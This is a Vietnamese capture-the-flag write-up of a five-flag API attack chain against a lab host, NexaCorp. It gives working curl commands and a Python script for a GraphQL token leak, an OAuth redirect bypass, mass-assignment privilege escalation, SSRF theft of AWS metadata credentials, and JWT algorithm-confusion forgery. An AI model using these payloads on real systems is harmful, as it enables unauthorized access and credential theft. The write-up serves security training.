# 🏆 CTF Write-up: NexaCorp Cloud Platform - API Attack Chain
**Mục tiêu:** Khai thác chuỗi 5 lỗ hổng API thực tế để xâm nhập từ một kẻ tấn công bên ngoài (không có tài khoản) cho đến khi chiếm quyền kiểm soát toàn bộ hệ thống và mở khóa Vault.

### 🔍 Bước 0: Dò quét và Thu thập thông tin (Reconnaissance)
Bắt đầu với một URL duy nhất: `http://nexacorp.ine.local`.
Quét các cổng đang mở bằng Nmap:
```bash
nmap -sC -sV -p- nexacorp.ine.local
```
**Kết quả:**
*   **Port 1337:** Web Frontend (Nginx). Trang chủ hiển thị giao diện đăng nhập.
*   **Port 8090:** Backend API (Node.js Express). Trả về lỗi khi truy cập trực tiếp nhưng có bật CORS.

Kiểm tra Source Code Frontend (nhấn F12 trên trình duyệt và tìm file Javascript `app.bundle.js`). Đây là một "kho báu" để lộ toàn bộ logic của Frontend, chứa các manh mối quan trọng cho cả 5 bước:
1. Cần một `recon_token` từ endpoint `debugInfo` của GraphQL.
2. Endpoint `/api/v2/users/me` có các trường ẩn `role`, `isAdmin`.
3. Có endpoint xuất PDF bị dính lỗi SSRF.
4. Có endpoint truy cập Vault dùng JWT thuật toán RS256 nhưng lại tin tưởng header `alg`.

---

### 🚩 Flag 1: Lộ lọt thông tin qua GraphQL (Information Disclosure)
**Mô tả:** Lập trình viên vô tình để lộ endpoint GraphQL `/api/graphql` không yêu cầu xác thực.
**Khai thác:** 
Sử dụng tính năng *Introspection* của GraphQL để biết cấu trúc object `DebugInfo`, phát hiện ra các trường `recon_token` và `flag`. Gửi truy vấn POST để lấy dữ liệu:

```bash
curl -X POST http://nexacorp.ine.local:8090/api/graphql \
-H "Content-Type: application/json" \
-d '{"query": "{ debugInfo { recon_token flag } }"}'
```

**Kết quả:** Thu được `recon_token` dùng để đăng nhập.
🔑 **Flag 1:** `r3c0n_js_bund13_gr4phql_l34k`

---

### 🚩 Flag 2: Bỏ qua kiểm tra OAuth Redirect URI (Redirect URI Bypass)
**Mô tả:** Khi có `recon_token`, hệ thống yêu cầu xác thực qua quy trình OAuth 2.0. Tuy nhiên, frontend bị lỗi Javascript không thể tự chuyển hướng. API phía Backend kiểm tra `redirect_uri` bằng hàm `startsWith()` rất lỏng lẻo.
**Khai thác:**
1. Chặn bắt request lấy mã `code`, chỉnh sửa tham số `redirect_uri` thành `https://app.nexacorp.io/callback` để vượt qua kiểm tra:
```bash
curl -i "http://nexacorp.ine.local:8090/oauth/authorize?client_id=nexacorp-prod&response_type=code&scope=openid+profile&state=bypass123&redirect_uri=https://app.nexacorp.io/callback&recon_token=[RECON_TOKEN]"
```
2. Lấy được mã `code` từ header `Location` (Ví dụ: `6cd36de829c...`).
3. Đổi mã `code` lấy `access_token`:
```bash
curl -X POST http://nexacorp.ine.local:8090/oauth/token \
-H "Content-Type: application/x-www-form-urlencoded" \
-d "grant_type=authorization_code&code=[MÃ_CODE]&client_id=nexacorp-prod&redirect_uri=https://app.nexacorp.io/callback"
```

**Kết quả:** Hệ thống trả về `access_token` để truy cập như một User bình thường.
🔑 **Flag 2:** `04uth_r3d1r3ct_ur1_byp4ss`

---

### 🚩 Flag 3: Leo thang đặc quyền (Mass Assignment / BOPLA)
**Mô tả:** Endpoint cập nhật thông tin người dùng `PUT /api/v2/users/me` không có cơ chế Whitelist các trường được phép sửa. Hacker có thể ghi đè các trường nhạy cảm như `role` và `isAdmin`.
**Khai thác:**
Gửi payload JSON gán thêm quyền `super-admin`:

```bash
curl -X PUT http://nexacorp.ine.local:8090/api/v2/users/me \
-H "Authorization: Bearer [ACCESS_TOKEN]" \
-H "Content-Type: application/json" \
-d '{
  "displayName": "Hacker",
  "email": "hacker@nexacorp.local",
  "role": "super-admin",
  "isAdmin": true
}'
```

**Kết quả:** Tài khoản được nâng cấp lên quyền Super Admin, cấp quyền truy cập vào các API nội bộ nhạy cảm.
🔑 **Flag 3:** `m4ss_4ss1gn_pr1v_3sc4l4t10n`

---

### 🚩 Flag 4: Giả mạo yêu cầu máy chủ (Blind SSRF)
**Mô tả:** Hệ thống có tính năng xuất báo cáo PDF (`/api/v2/reports/generate`) sử dụng Chromium/Puppeteer để render HTML. Lỗ hổng cho phép chèn thẻ `<Iframe>` để ép máy chủ truy cập các tài nguyên nội bộ.
**Khai thác:**
Chèn iframe trỏ vào địa chỉ IP nội bộ của AWS Cloud Metadata:

```bash
curl -X POST http://nexacorp.ine.local:8090/api/v2/reports/generate \
-H "Authorization: Bearer [ACCESS_TOKEN]" \
-H "Content-Type: application/json" \
-d '{
  "template": "<html><body><iframe src=\"http://169.254.169.254/latest/meta-data/iam/security-credentials/nexacorp-prod-role\"></iframe></body></html>"
}'
```

**Kết quả:** Server render file PDF và in ra log chứa toàn bộ khóa AWS Access Key nội bộ cùng với cờ.
🔑 **Flag 4:** `bl1nd_ssrf_pdf_r3nd3r_3xf1l`

---

### 🚩 Flag 5: Ký giả mạo JWT (JWT Algorithm Confusion - RS256 to HS256)
**Mô tả:** API cuối cùng `/api/vault/critical-secrets` yêu cầu một JWT có role `super-admin` và được ký bằng thuật toán RS256 (Bất đối xứng). Tuy nhiên, server mắc lỗi khi tin tưởng hoàn toàn vào tham số `alg` trên Header của Token.
**Khai thác:**
1. Lấy Public Key của server tại `http://nexacorp.ine.local:1337/.well-known/jwks.json`.
2. Lấy chuỗi base64 trong trường `x5c` giải mã thành Public Key dạng PEM.
3. Chỉnh sửa Header JWT thành `{"alg": "HS256"}` (Thuật toán đối xứng).
4. Dùng chính Public Key lấy được ở bước 1 làm **Secret Key** để ký HMAC-SHA256 cho token mới.

*Script Python tự động giả mạo JWT:*
```python
import hmac
import hashlib
import base64

# Base64 từ trường x5c
x5c_b64 = "LS0tLS1CRUdJTiBQVUJMSUMgS0VZLS0tLS0KTUlJQklqQU5CZ2txaGtpRzl3MEJBUUVGQUFPQ0FROEFNSUlCQ2dLQ0FRRUExVXNWS1ZTb1JSY3pJdm5pL0crRgpjZHJQblVKT25WSjZqK2JxM2EwUnlsR1hCVStpWi9FZWp4c1RRQm44RFoyZlpXdVhLcW1JOHJtYUV1bmFnNmh6CjdBeFZFakhDSGJZeFNGdndKbEpLRm9HbjhDb1lQdVBpTjhMM1VCRHhCWHNoSks3L0dSUHNXRmhRSUNpWStQbzgKLzUzOVV2UWt0RzUrRmJHTDFVNlhmN21yRmVML3F3Y3RZQkI1VmhTaFVoWjhia3NFTUdXb2JJWlNFSGRwanVLdQptRFdFbEZ1QlVmZWtqNVVwRU1sb3lrNnZnWndQZjZRcVVEMGVUckdnaDU1Rk04eDBZT0RtZXNMR2VHc1JUbWRYCit6d2lKZjlBSGlVd2Y2NGFNMjdDSUNJbGNKVXZaV1RCbHZaUmFyYzdTaGhTOFZFakd3TnZLejNYRit1QTkwUkcKclFJREFRQUIKLS0tLS1FTkQgUFVCTElDIEtFWS0tLS0tCg=="
public_key = base64.b64decode(x5c_b64)

header = '{"alg":"HS256","typ":"JWT"}'
payload = '{"role":"super-admin"}'

def b64url(s):
    return base64.urlsafe_b64encode(s).replace(b'=', b'').decode('utf-8')

unsigned_token = b64url(header.encode()) + "." + b64url(payload.encode())
sig = hmac.new(public_key, unsigned_token.encode(), hashlib.sha256).digest()
jwt = unsigned_token + "." + b64url(sig)

print(jwt)
```

5. Gửi Token vừa rèn được lên Server:
```bash
curl -X GET http://nexacorp.ine.local:8090/api/vault/critical-secrets \
-H "Authorization: Bearer [FORGED_JWT]"
```

**Kết quả:** Server chấp nhận Token giả mạo, mở Vault bảo mật và trả về cờ cuối cùng.
🔑 **Flag 5:** `jwt_4lg0_c0nfus10n_rs2hs`